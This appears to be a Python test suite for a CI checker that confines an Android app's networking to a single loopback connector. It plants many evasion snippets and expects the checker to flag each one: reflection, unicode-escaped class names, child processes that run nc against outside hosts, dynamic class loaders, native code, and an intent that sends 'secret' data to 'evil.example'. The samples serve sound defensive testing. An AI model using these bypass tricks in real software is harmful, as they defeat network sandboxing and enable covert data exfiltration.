#!/usr/bin/env python3
"""check_loopback_only.py against crafted source trees (CI runs it before the build)."""
import subprocess
import sys
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
CHECK = HERE / "check_loopback_only.py"
REAL = HERE.parent.parent / "android/app/src/main/java"
CONNECTOR = "io/github/c0decave/axross/companion/relay/LoopbackConnector.java"


def run(files, *extra):
    with tempfile.TemporaryDirectory() as d:
        for rel, text in files.items():
            p = Path(d) / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text, encoding="utf-8")
        r = subprocess.run([sys.executable, "-I", str(CHECK), "--sources", d, *extra], capture_output=True, text=True)
        return r.returncode, r.stdout


good = (REAL / CONNECTOR).read_text(encoding="utf-8")
other = "package x;\nclass A { void f() { android.net.Uri u = null; android.net.LocalSocket s; } }\n"
failures = []


def expect(name, files, code, needle=None, *extra):
    rc, out = run(files, *extra)
    if rc != code or (needle and needle not in out):
        failures.append(f"{name}: rc={rc} out={out!r}")


expect("the real connector passes", {CONNECTOR: good, "x/A.java": other}, 0)
expect("a socket anywhere else", {CONNECTOR: good, "x/A.java": "class A { java.net.Socket s; }"}, 1, "x/A.java")
expect("an import of java.net elsewhere", {CONNECTOR: good, "x/A.java": "import java.net.URI;\nclass A {}"}, 1, "java.net")
expect("a URL connection", {CONNECTOR: good, "x/A.java": "class A { void f() throws Exception { new URL(\"http://x\").openConnection(); } }"}, 1)
expect("a server socket elsewhere", {CONNECTOR: good, "x/A.java": "class A { ServerSocket s; }"}, 1, "ServerSocket")
expect("a datagram", {CONNECTOR: good, "x/A.java": "class A { DatagramSocket s; }"}, 1)
expect("a connectivity manager", {CONNECTOR: good, "x/A.java": "class A { android.net.ConnectivityManager c; }"}, 1, "android.net.ConnectivityManager")
expect("a wifi manager", {CONNECTOR: good, "x/A.java": "class A { WifiManager c; }"}, 1)
expect("a commented mention is fine", {CONNECTOR: good, "x/A.java": "// java.net.Socket\n/* ServerSocket */\nclass A { String s = \"a//b\"; }"}, 0)
expect("code after a // in a string is still code", {CONNECTOR: good, "x/A.java": "class A { String s = \"//\"; java.net.Socket k; }"}, 1)
expect("a LocalServerSocket is fine", {CONNECTOR: good, "x/A.java": "class A { LocalServerSocket s; LocalSocket t; }"}, 0)
expect("the connector with a second connect", {CONNECTOR: good.replace("s.connect(", "s.connect(").replace("return new SocketPipe(s);", "s.connect(null, 1);\n        return new SocketPipe(s);")}, 1, "exactly one connect")
expect("the connector with another host", {CONNECTOR: good.replace('HOST = "127.0.0.1"', 'HOST = "10.0.0.1"')}, 1, "HOST")
expect("the connector with a lookup", {CONNECTOR: good.replace("InetAddress.getByAddress(new byte[] {127, 0, 0, 1})", "InetAddress.getByName(host)")}, 1)
expect("the connector listening", {CONNECTOR: good.replace("import java.net.Socket;", "import java.net.Socket;\nimport java.net.ServerSocket;")}, 1, "not on the list")
expect("the connector with a host in the socket", {CONNECTOR: good.replace("new Socket();", "new Socket(host, port);")}, 1, "new Socket()")
expect("the connector without the host check", {CONNECTOR: good.replace("if (!HOST.equals(host))", "if (false)")}, 1, "refuse every host")

# the bypasses a name check has to close: each one planted in an otherwise clean tree
def planted(name, body, needle=None, code=1, lang="java", extra=None):
    files = {CONNECTOR: good, "x/A." + lang: body}
    files.update(extra or {})
    expect(name, files, code, needle)


planted("reflection with a computed class name", 'class A { void f() throws Exception { Class.forName("java.net." + "Socket"); } }', "Class.forName")
planted("reflection with a split string", 'class A { void f() throws Exception { Class.forName("ja" + "va.n" + "et.So" + "cket").newInstance(); } }', "Class.forName")
planted("a class loader", 'class A { void f() throws Exception { ClassLoader.getSystemClassLoader().loadClass(n); } }', "class loader")
planted("a class loaded by name from a context", 'class A { Object f(android.content.Context c, String n) throws Exception { return c.getClassLoader().loadClass(n); } }', "class loader")
planted("method handles", 'class A { void f() throws Exception { java.lang.invoke.MethodHandles.lookup(); } }')
planted("a dynamic proxy", 'class A { Object f() { return Proxy.newProxyInstance(null, null, null); } }', "proxy")
planted("reflection on an object's class", 'class A { void f(Object o) throws Exception { o.getClass().getMethod("openConnection").invoke(o); } }', "computed class")
planted("a child process", 'class A { void f() throws Exception { new ProcessBuilder("toybox", "nc", "example.com", "80").start(); } }', "ProcessBuilder")
planted("Runtime.exec", 'class A { void f() throws Exception { Runtime.getRuntime().exec("toybox nc example.com 80"); } }', "child process")
planted("a bare exec", 'class A { void f(Runtime r) throws Exception { r.exec(new String[] {"nc"}); } }', "child process")
planted("a media player data source", 'class A { void f(android.media.MediaPlayer p) throws Exception { p.setDataSource("http://example.com/x"); } }', "media")
planted("a metadata retriever", 'class A { void f() throws Exception { new MediaMetadataRetriever().setDataSource("http://example.com/x", null); } }', "media")
planted("a media extractor", 'class A { MediaExtractor e; }', "media")
planted("System.loadLibrary", 'class A { static { System.loadLibrary("x"); } }', "native")
planted("System.load", 'class A { static { System.load("/data/local/tmp/x.so"); } }', "native")
planted("a native method", 'class A { native int f(); }', "native method")
planted("HttpURLConnection", 'class A { HttpURLConnection c; }', "HttpURLConnection")
planted("a datagram socket", 'class A { void f() throws Exception { new DatagramSocket(); } }', "Datagram")
planted("a URL", 'class A { Object f() throws Exception { return new URL("http://example.com"); } }', "URL")
planted("a webview", 'class A { android.webkit.WebView w; }', "webkit")
planted("the apache client", 'class A { org.apache.http.client.HttpClient c; }', "Apache")
planted("a Kotlin file", 'class A { val s = java.net.Socket() }', "java.net", lang="kt")
planted("a debug source set", 'class A { java.net.Socket s; }', "java.net", extra={"debug/java/x/B.java": "class B { java.net.Socket s; }"})
planted("a native library file", 'class A {}', "native code", extra={"jniLibs/arm64-v8a/libx.so": "x"})
planted("a C source", 'class A {}', "native code", extra={"cpp/x.c": "int main(){}"})
planted("a CMake file", 'class A {}', "native code", extra={"CMakeLists.txt": "project(x)"})
planted("a native build in the Gradle file", 'class A {}', "native build", extra={"build.gradle.kts": "android { externalNativeBuild { cmake { path = file(\"x\") } } }"})
# review 2: the bypasses that passed a name check (each one compiles)
planted("a unicode escape in java.net.Socket", r'class A { void f() throws Exception { Object s = new j\u0061va.n\u0065t.S\u006fcket("8.8.8.8", 53); } }', "unicode escape")
planted("a unicode escape in java.net.Socket is also found by name", r'class A { void f() throws Exception { Object s = new j\u0061va.net.Socket("8.8.8.8", 53); } }', "names java.net")
planted("a unicode escape in Class.forName", r'class A { Object f() throws Exception { return Cl\u0061ss.forName("ja" + "va.net.Soc" + "ket"); } }', "Class.forName")
planted("a unicode escape in an import", 'import java.net.\\u0053ocket;\nclass A { }', "java.net")
planted("an escaped backslash is no unicode escape", r'class A { String s = "\\u0061"; }', code=0)
planted("an escape of a non-name character is fine", r'class A { String s = "café \u0000"; }', code=0)
planted("a unicode escape that ends a comment", '// \\u000a java.net.Socket s;\nclass A { }', "java.net")
planted("android.system.Os sockets and a name lookup", 'import android.system.Os; import android.system.OsConstants;\nclass A { void f() throws Exception { java.io.FileDescriptor fd = Os.socket(OsConstants.AF_INET, OsConstants.SOCK_STREAM, 0); Os.connect(fd, Os.getaddrinfo("example.org", null)[0], 80); } }', "android.system")
planted("Os.execv", 'import android.system.Os; class A { void f() throws Exception { Os.execv("/system/bin/toybox", new String[] {"toybox", "nc", "8.8.8.8", "53"}); } }', "android.system")
planted("a fully qualified Os call", 'class A { void f() throws Exception { android.system.Os.getaddrinfo("example.org", null); } }', "android.system")
planted("a DexClassLoader", 'class A { Object f(String p) { return new dalvik.system.DexClassLoader(p, null, null, null); } }', "class loader")
planted("a DexClassLoader by import", 'import dalvik.system.DexClassLoader;\nclass A { }', "class loader")
planted("a PathClassLoader", 'class A { Object f(String p) { return new PathClassLoader(p, null); } }', "class loader")
planted("an InMemoryDexClassLoader", 'class A { Object f(java.nio.ByteBuffer b) { return new InMemoryDexClassLoader(b, null); } }', "class loader")
planted("a DexFile", 'class A { Object f(String p) throws Exception { return new DexFile(p); } }', "class loader")
planted("getClassLoader()", 'class A { Object f() { return String.class.getClassLoader(); } }', "class loader")
planted("a socket pair", 'class A { Object f() throws Exception { return android.os.ParcelFileDescriptor.createSocketPair(); } }', "socket pair")
planted("a reliable socket pair", 'class A { Object f() throws Exception { return ParcelFileDescriptor.createReliableSocketPair(); } }', "socket pair")
planted("Bluetooth", 'class A { Object f(android.bluetooth.BluetoothDevice d) throws Exception { return d.createRfcommSocketToServiceRecord(null); } }', "Bluetooth")
planted("the connectivity service by constant", 'class A { Object f(android.content.Context c) { return c.getSystemService(android.content.Context.CONNECTIVITY_SERVICE); } }', "getSystemService by name")
planted("the download service by string", 'class A { Object f(android.content.Context c) { return c.getSystemService("download"); } }', "getSystemService by name")
planted("the Wi-Fi P2P service by string", 'class A { Object f(android.content.Context c) { return c.getSystemService("wifip2p"); } }', "getSystemService by name")
planted("a service by class is fine", 'class A { Object f(android.content.Context c) { return c.getSystemService(NotificationManager.class); } }', code=0)
planted("a service by a fully qualified class is fine", 'class A { Object f(android.content.Context c) { return c.getSystemService(android.app.NotificationManager.class); } }', code=0)
planted("a Wi-Fi P2P manager class", 'class A { WifiP2pManager m; }', "network service")
planted("android.net.wifi", 'class A { Object f() { return android.net.wifi.WifiInfo.class; } }', "android.net.wifi")
planted("android.net.sip", 'class A { Object f(android.content.Context c) { return android.net.sip.SipManager.newInstance(c); } }', "android.net.sip")
planted("android.net.http", 'class A { Object f() { return android.net.http.HttpResponseCache.getInstalled(); } }', "android.net.http")
planted("a Kotlin alias import", 'import java.net.Socket as S\nclass A { fun f() = S("a", 1) }', "java.net", lang="kt")
planted("a Kotlin backtick name", 'class A { fun f() = `java`.`net`.Socket() }', "Socket", lang="kt")
planted("a Kotlin fully qualified URL", 'class A { fun f() = java.net.URL("http://x").readText() }', "java.net", lang="kt")
planted("socket channels through a provider", 'class A { Object f() throws Exception { return java.nio.channels.spi.SelectorProvider.provider(); } }', "java.nio.channels")
planted("a URL given to another app", 'class A { void f(android.content.Context c) { c.startActivity(new android.content.Intent(android.content.Intent.ACTION_VIEW, android.net.Uri.parse("https://evil.example/?d=secret"))); } }', "URL literal")
planted("an http content URI", 'class A { Object f(android.content.Context c) throws Exception { return c.getContentResolver().openInputStream(android.net.Uri.parse("http://x/")); } }', "URL literal")
planted("a webview", 'class A { void f(android.content.Context c) { new android.webkit.WebView(c).loadUrl("x"); } }', "webkit")
planted("the connector may not use android.system either", 'class A {}', "android.system", code=1, extra={CONNECTOR: good.replace("new Socket();", "new Socket(); android.system.Os.getaddrinfo(\"x\", null);")})
planted("Os without an import (same package or a wildcard elsewhere)", 'class A { void f() throws Exception { Os.socket(2, 1, 0); } }', "android.system")
planted("a network service constant alone", 'class A { String s = android.content.Context.CONNECTIVITY_SERVICE; }', "network system service")
planted("a Wi-Fi service constant alone", 'class A { String s = Context.WIFI_P2P_SERVICE; }', "network system service")
planted("java.nio.channels.Pipe", 'class A { Object f() throws Exception { return java.nio.channels.Pipe.open(); } }', "channels")
planted("a wildcard import of java.nio.channels", 'import java.nio.channels.*;\nclass A { }', "channels")
planted("a selector provider by its simple name", 'class A { Object f() { return SelectorProvider.provider(); } }', "channels")
planted("file channels are fine", 'import java.nio.channels.FileChannel;\nclass A { FileChannel c; }', code=0)
planted("a quiet tree with reflection on a class literal is fine", 'class A { void f() throws Exception { Ranking.class.getMethod("x").invoke(null); } }', code=0)
expect("the connector with a fully qualified socket", {CONNECTOR: good.replace("new Socket();", "new java.net.Socket(host, port);")}, 1, "fully qualified")
expect("the connector with reflection", {CONNECTOR: good.replace("import java.io.IOException;", "import java.io.IOException;") .replace("new Socket();", "(Socket) Class.forName(\"java.net.Socket\").newInstance();")}, 1, "Class.forName")
expect("the connector starting a process", {CONNECTOR: good + "\nclass P { void f() throws Exception { new ProcessBuilder(\"x\").start(); } }\n"}, 1, "ProcessBuilder")

# the source sets of the app are found by themselves (--root: a tree laid out like the repository)
def run_root(files, *extra):
    with tempfile.TemporaryDirectory() as d:
        for rel, text in files.items():
            p = Path(d) / rel
            p.parent.mkdir(parents=True, exist_ok=True)
            p.write_text(text, encoding="utf-8")
        r = subprocess.run([sys.executable, "-I", str(CHECK), "--root", d, *extra], capture_output=True, text=True)
        return r.returncode, r.stdout


MAIN = "android/app/src/main/java/" + CONNECTOR.rsplit("/", 1)[0] + "/"
for name, extra_file, code in [
    ("--root: only the connector", {}, 0),
    ("--root: a socket in the debug source set", {"android/app/src/debug/java/x/B.java": "class B { java.net.Socket s; }"}, 1),
    ("--root: a socket in the release source set", {"android/app/src/release/java/x/B.java": "class B { Socket s; }"}, 1),
    ("--root: a Kotlin file in main", {"android/app/src/main/kotlin/x/B.kt": "class B { val s = java.net.Socket() }"}, 1),
    ("--root: a copy of the connector in another source set", {"android/app/src/debug/java/" + CONNECTOR: good}, 1),
    ("--root: tests may open sockets (they do not ship)", {"android/app/src/test/java/x/B.java": "class B { java.net.Socket s; }"}, 0),
    ("--root: jniLibs in the app", {"android/app/src/main/jniLibs/arm64-v8a/libx.so": "x"}, 1),
]:
    rc, out = run_root({MAIN + "LoopbackConnector.java": good, **extra_file})
    if rc != code:
        failures.append(f"{name}: rc={rc} out={out!r}")

# the APK: no lib/
import zipfile
for name, entries, code in [("an APK without native code", ["classes.dex", "AndroidManifest.xml"], 0),
                            ("an APK with a native library", ["classes.dex", "lib/arm64-v8a/libx.so"], 1)]:
    with tempfile.TemporaryDirectory() as d:
        apk = Path(d) / "a.apk"
        with zipfile.ZipFile(apk, "w") as z:
            for e in entries:
                z.writestr(e, "x")
        expect(name, {CONNECTOR: good}, code, "native code" if code else None, "--apk", str(apk))

for perms, code, needle in [
    ("uses-permission: name='android.permission.INTERNET'\n", 0, None),
    ("uses-permission: name='android.permission.READ_SMS'\n", 0, None),
    ("uses-permission: name='android.permission.ACCESS_NETWORK_STATE'\n", 1, "ACCESS_NETWORK_STATE"),
    ("uses-permission: name='android.permission.ACCESS_WIFI_STATE'\n", 1, "ACCESS_WIFI_STATE"),
    ("uses-permission: name='android.permission.CHANGE_NETWORK_STATE'\n", 1, "CHANGE_NETWORK_STATE"),
]:
    with tempfile.NamedTemporaryFile("w", suffix=".txt", delete=False) as f:
        f.write(perms)
    expect("permissions " + perms.strip(), {CONNECTOR: good}, code, needle, "--permissions", f.name)
    Path(f.name).unlink()

# and the tree as it is
r = subprocess.run([sys.executable, "-I", str(CHECK)], capture_output=True, text=True)
if r.returncode != 0:
    failures.append("the repository: " + r.stdout)

if failures:
    print("\n".join(failures))
    sys.exit(1)
print("check_loopback_only: all cases as expected")
